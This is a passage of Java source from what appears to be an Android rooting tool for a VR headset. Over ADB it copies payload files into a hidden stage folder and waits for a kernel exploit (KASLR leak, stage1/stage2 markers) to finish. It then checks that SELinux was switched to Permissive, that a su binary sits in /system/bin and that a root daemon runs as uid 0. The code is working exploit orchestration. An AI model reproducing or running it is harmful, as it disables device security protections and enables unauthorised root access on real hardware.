        String cmd = "printf '%s\\n' '" + bootId + "' > /data/local/tmp/.sx7k/sxb || exit 1\ntest \"$(cat /data/local/tmp/.sx7k/sxb)\" = '" + bootId + "' || exit 1\necho BOOT_MARKER_SET\n";
        WadbShellResult r = adb(cmd, 0x2710);
        String out = combined(r);
        if (out.contains("BOOT_MARKER_SET") && r.getExitCode() == 0) {
            note(l, "  Boot marker set for this try.");
            return;
        }
        throw new IOException("Could not write the one-attempt boot marker: " + combined(r));
    }

    private static String sha256(File f) throws IOException {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            try (FileInputStream in = new FileInputStream(f)) {
                byte[] buf = new byte[0x10000];
                int n;
                while ((n = in.read(buf)) > 0) {
                    md.update(buf, 0, n);
                }
            }
            StringBuilder sb = new StringBuilder();
            for (byte b : md.digest()) {
                sb.append(String.format(Locale.US, "%02x", b));
            }
            return sb.toString();
        } catch (NoSuchAlgorithmException e) {
            throw new IOException("SHA-256 is not available");
        }
    }

    private static boolean shellCanRead(String path) {
        try {
            WadbShellResult r = adb("test -r \"" + path + "/groot_run\" && test -r \"" + path + "/sl_core64\" && echo STAGE_READ", 0x2710);
            return r.getExitCode() == 0 && r.getStdout().contains("STAGE_READ");
        } catch (Exception e) {
            return false;
        }
    }

    private static String shellText(String cmd, int timeoutMs) throws IOException {
        return combined(adb(cmd, timeoutMs));
    }

    private static String sq(String s) {
        return "'" + s.replace("'", "'\\''") + "'";
    }

    private static void stageFiles(Listener l, Profile profile, String localPath, Map<String, String> localHashes) throws IOException {
        Map<String, String> remoteHashes = prepareAndHash(profile, localHashes.keySet());

        List<String> needCopy = new ArrayList<>();
        for (Map.Entry<String, String> e : localHashes.entrySet()) {
            String remoteHash = remoteHashes == null ? null : remoteHashes.get(e.getKey());
            if (remoteHash == null || !remoteHash.equalsIgnoreCase(e.getValue())) {
                needCopy.add(e.getKey());
            }
        }
        boolean allMatched = needCopy.isEmpty();
        if (!needCopy.contains(profile.runner)) {
            needCopy.add(profile.runner);
        }
        if (allMatched) {
            note(l, "  Payload is already staged on the headset; " + (localHashes.size() - 1) + " file hashes match. Refreshing the runner script.");
        }

        StringBuilder batch = new StringBuilder();
        for (String asset : ASSETS) {
            String dn = deviceName(profile, asset);
            if (!needCopy.contains(dn)) continue;
            String cpCmd = "cp \"" + localPath + "/" + asset + "\" \"/data/local/tmp/.sx7k/" + dn + "\" || echo CP_FAIL_" + dn + "\n";
            if ("groot_payload.sh".equals(asset)) {
                cpCmd = cpCmd + "cp \"" + localPath + "/" + asset + "\" \"/data/local/tmp/" + dn + "\" || echo CP_FAIL_ROOT_" + dn + "\n";
            }
            if (batch.length() > 0 && batch.length() + cpCmd.length() > 0xa28) {
                runStage(batch.toString());
                batch.setLength(0);
            }
            batch.append(cpCmd);
        }
        if (batch.length() > 0) {
            runStage(batch.toString());
        }

        String chmod = chmodLines(profile);
        String hashCmd = hashLine(localHashes.keySet());
        String copyRunnerCmd = chmod + hashCmd
                + "cmp -s \"/data/local/tmp/.sx7k/" + profile.runner + "\" \"/data/local/tmp/" + profile.runner + "\" || echo CP_FAIL_ROOTCOPY\necho STAGE_COPIED\n";
        String out = runStage(copyRunnerCmd);
        if (!out.contains("STAGE_COPIED")) {
            throw new IOException("Staging failed on the headset: " + out);
        }
        Map<String, String> finalHashes = parseHashes(out);
        for (Map.Entry<String, String> e : localHashes.entrySet()) {
            String got = finalHashes.get(e.getKey());
            if (got == null || !got.equalsIgnoreCase(e.getValue())) {
                throw new IOException("Staged file " + e.getKey() + " does not match the APK (got '" + got + "').");
            }
        }
        note(l, "  " + needCopy.size() + " of " + ASSETS.length + " payload files copied to the hidden stage folder; all hashes match.");
    }

    private static String stageToDownloads(Context ctx, Profile profile) throws IOException {
        ContentResolver cr = ctx.getContentResolver();
        String relPath = Environment.DIRECTORY_DOWNLOADS + "/Kaizoku/";
        for (String asset : ASSETS) {
            try {
                cr.delete(MediaStore.Downloads.EXTERNAL_CONTENT_URI,
                        "_display_name=? AND relative_path=?", new String[]{asset, relPath});
            } catch (Exception ignored) {
            }
            ContentValues values = new ContentValues();
            values.put("_display_name", asset);
            values.put("mime_type", "application/octet-stream");
            values.put("relative_path", relPath);
            values.put("is_pending", Integer.valueOf(1));
            Uri uri = cr.insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, values);
            if (uri == null) {
                throw new IOException("Could not create a Downloads entry for " + asset);
            }
            byte[] bytes = Vault.payload(ctx, profile.id, asset);
            try (OutputStream out = cr.openOutputStream(uri)) {
                if (out == null) {
                    throw new IOException("Could not open a Downloads file for " + asset);
                }
                out.write(bytes);
            } finally {
                Arrays.fill(bytes, (byte) 0);
            }
            ContentValues done = new ContentValues();
            done.put("is_pending", Integer.valueOf(0));
            cr.update(uri, done, null, null);
        }
        return "/sdcard/" + Environment.DIRECTORY_DOWNLOADS + "/Kaizoku";
    }

    private static String tail(String text, int n) {
        String[] lines = text.split("\n");
        StringBuilder sb = new StringBuilder();
        int start = Math.max(0, lines.length - n);
        for (int i = start; i < lines.length; i++) {
            if (!lines[i].trim().isEmpty()) {
                sb.append(lines[i]).append('\n');
            }
        }
        return sb.toString().trim();
    }

    private static String text(Throwable t) {
        String msg = t.getMessage();
        if (msg == null || msg.isEmpty()) {
            return t.getClass().getSimpleName();
        }
        return msg;
    }

    private static void verify(String bootId, Profile profile) throws IOException {
        for (int attempt = 1; attempt <= 3; attempt++) {
            try {
                verifyOnce(bootId, profile);
                return;
            } catch (IOException e) {
                String msg = text(e);
                boolean retryable = !msg.contains("No ADB shell")
                        && !msg.contains("Could not read the result over ADB")
                        && !msg.contains("headset restarted");
                if (attempt >= 3 || !retryable) {
                    throw e;
                }
                pause(0x258);
            }
        }
    }

    private static void verifyOnce(String bootId, Profile profile) throws IOException {
        String cmd = "echo ===META_BEGIN===\necho BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)\necho ENFORCE=$(getenforce)\necho ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)\necho ROOT_MGR_PKGS=$(pm list packages 2>/dev/null | grep -iE "
                + MGR_RE
                + " | tr '\\n' ' ')\nls -l /system/bin/su /system/bin/kumper 2>/dev/null\necho ===META_END===\necho ===RESULT_BEGIN===\ncat /data/local/tmp/.sx7k/sxres 2>/dev/null\necho ===RESULT_END===\necho ===PAYLOAD_RESULT_BEGIN===\ncat /data/local/tmp/.sx7k/sxpay 2>/dev/null\necho ===PAYLOAD_RESULT_END===\necho ===SESSION_LOG_BEGIN===\ngrep -F -e SESSION_DONE -e app_uid_su=0 -e app_uid_su_rc=0 -e root_backend=kumper -e 'FINAL_ENFORCE=Permissive raw=0' /data/local/tmp/.sx7k/sxlog 2>/dev/null | tail -n 40\necho ===SESSION_LOG_END===\n";

        String output = null;
        IOException lastEx = null;
        for (int i = 0; i < 2 && output == null; i++) {
            try {
                output = combined(adb(cmd, 0x7530));
            } catch (IOException e) {
                lastEx = e;
                pause(0x190);
            }
        }
        if (output == null) {
            throw new IOException("Could not read the result over ADB: " + (lastEx == null ? "no output" : text(lastEx)));
        }

        String meta = between(output, "===META_BEGIN===", "===META_END===");
        if (!bootId.equals(marked(meta, "BOOT_ID"))) {
            throw new IOException("The headset restarted during the run. Try again on the new boot.");
        }
        if (!"Permissive".equals(marked(meta, "ENFORCE")) || !"0".equals(marked(meta, "ENFORCE_RAW"))) {
            throw new IOException("SELinux is not Permissive after the run (getenforce=" + marked(meta, "ENFORCE") + ").");
        }
        String mgrPkgs = marked(meta, "ROOT_MGR_PKGS");
        if (!mgrPkgs.isEmpty()) {
            Rooter.leftover = mgrPkgs;
        }
        if (!meta.contains("/system/bin/su") || !meta.contains("/system/bin/kumper")) {
            throw new IOException("The /system/bin/su link of the KumperSU runtime is missing:\n" + meta);
        }

        String resultBlock = between(output, "===RESULT_BEGIN===", "===RESULT_END===");
        for (String token : new String[]{"ROOTBEER_RESULT=1", "payload_rc=0", "enforce=0", "root_backend=kumper"}) {
            if (!Pattern.compile("(?m)^" + Pattern.quote(token) + "$").matcher(resultBlock).find()) {
                throw new IOException("The root result file is missing '" + token + "':\n" + resultBlock);
            }
        }

        String payloadBlock = between(output, "===PAYLOAD_RESULT_BEGIN===", "===PAYLOAD_RESULT_END===");
        if (!Pattern.compile("(?m)^sl_kumper=(ok|already_active)").matcher(payloadBlock).find()) {
            throw new IOException("The built-in KumperSU runtime did not report success:\n" + payloadBlock);
        }
        if (!Pattern.compile("(?m)^sl_kumper_app=none$").matcher(payloadBlock).find() && Rooter.leftover.isEmpty()) {
            Matcher pkgM = Pattern.compile("(?m)^sl_kumper_app=present pkg=(.*)$").matcher(payloadBlock);
            Rooter.leftover = pkgM.find() ? pkgM.group(1).trim() : "unknown package";
        }

        String sessionLog = between(output, "===SESSION_LOG_BEGIN===", "===SESSION_LOG_END===");
        for (String token : new String[]{"SESSION_DONE", "app_uid_su=0", "app_uid_su_rc=0", "root_backend=kumper", "FINAL_ENFORCE=Permissive raw=0"}) {
            if (!sessionLog.contains(token)) {
                throw new IOException("The session log is missing '" + token + "'. Last lines:\n" + tail(sessionLog, 0x19));
            }
        }

        String suOut;
        try {
            suOut = combined(adb("su -c 'id; getenforce; pidof kumperd; /debug_ramdisk/kumper64 -c' 2>&1", 0x7530));
        } catch (IOException e) {
            throw new IOException("Could not ask su: " + text(e));
        }
        if (!suOut.contains("uid=0(root)") || !suOut.contains("context=u:r:kumper:s0")) {
            throw new IOException("su did not answer as uid 0 in the root context:\n" + suOut);
        }
        boolean daemonRunning = false;
        for (String line : suOut.split("\n")) {
            if (line.trim().matches("\\d+(\\s+\\d+)*")) {
                daemonRunning = true;
            }
        }
        if (!daemonRunning) {
            throw new IOException("The root daemon is not running:\n" + suOut);
        }
        if (suOut.contains(profile.code)) {
            return;
        }
        throw new IOException("The root build is not the expected one:\n" + suOut);
    }

    private static String waitForFinish(Listener l) throws IOException {
        long deadline = System.currentTimeMillis() + 0xdbba0L;
        int quiet = 0;
        while (System.currentTimeMillis() < deadline) {
            try {
                if (!Adb.connected()) {
                    Adb.ensureConnected(0x2710L);
                }
                String out = combined(adb("grep -c GROOT_BRIDGE_DONE /data/local/tmp/.sx7k/sxexp 2>/dev/null\ngrep -q 'EXPLOIT_RC=' /data/local/tmp/.sx7k/sxexp 2>/dev/null && echo EXPLOIT_RC_FOUND\n", 0x3a98));
                String firstLine = out.isEmpty() ? "" : out.split("\n")[0].trim();
                if (firstLine.equals("1") || out.contains("EXPLOIT_RC_FOUND")) {
                    try {
                        return combined(adb("grep -E '^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)' /data/local/tmp/.sx7k/sxexp 2>/dev/null\necho WAIT_DONE\n", 0x7530));
                    } catch (Exception ignored) {
                        // fall through to sleep + retry
                    }
                } else if (firstLine.equals("0") || firstLine.isEmpty()) {
                    int old = quiet;
                    quiet = old + 1;
                    if (old % 10 == 0) {
                        note(l, "  Exploit still running...");
                    }
                }
            } catch (Exception ignored) {
            }
            try {
                Thread.sleep(0x12c);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            }
        }
        throw new IOException("The exploit did not finish within 15 minutes. Restart the headset and try again.");
    }

    private static void wakeDisplay(boolean isEureka) {
        if (!isEureka) return;
        try {
            adb("input keyevent 224 >/dev/null 2>&1\n", 0x3a98);
        } catch (IOException ignored) {
        }
    }

    static void wipeStage(Context ctx) {
        try {
            File base = ctx.getExternalFilesDir(null);
            if (base != null) {
                deleteTree(new File(base, "stage"));
            }
        } catch (Exception ignored) {
        }
        try {
            ContentResolver cr = ctx.getContentResolver();
            for (String name : new String[]{"Kaizoku", "KumperSU"}) {
                String relPath = Environment.DIRECTORY_DOWNLOADS + "/" + name + "/";
                for (String asset : ASSETS) {
                    try {
                        cr.delete(MediaStore.Downloads.EXTERNAL_CONTENT_URI,
                                "_display_name=? AND relative_path=?", new String[]{asset, relPath});
                    } catch (Exception ignored) {
                    }
                }
            }
        } catch (Exception ignored) {
        }
    }
}
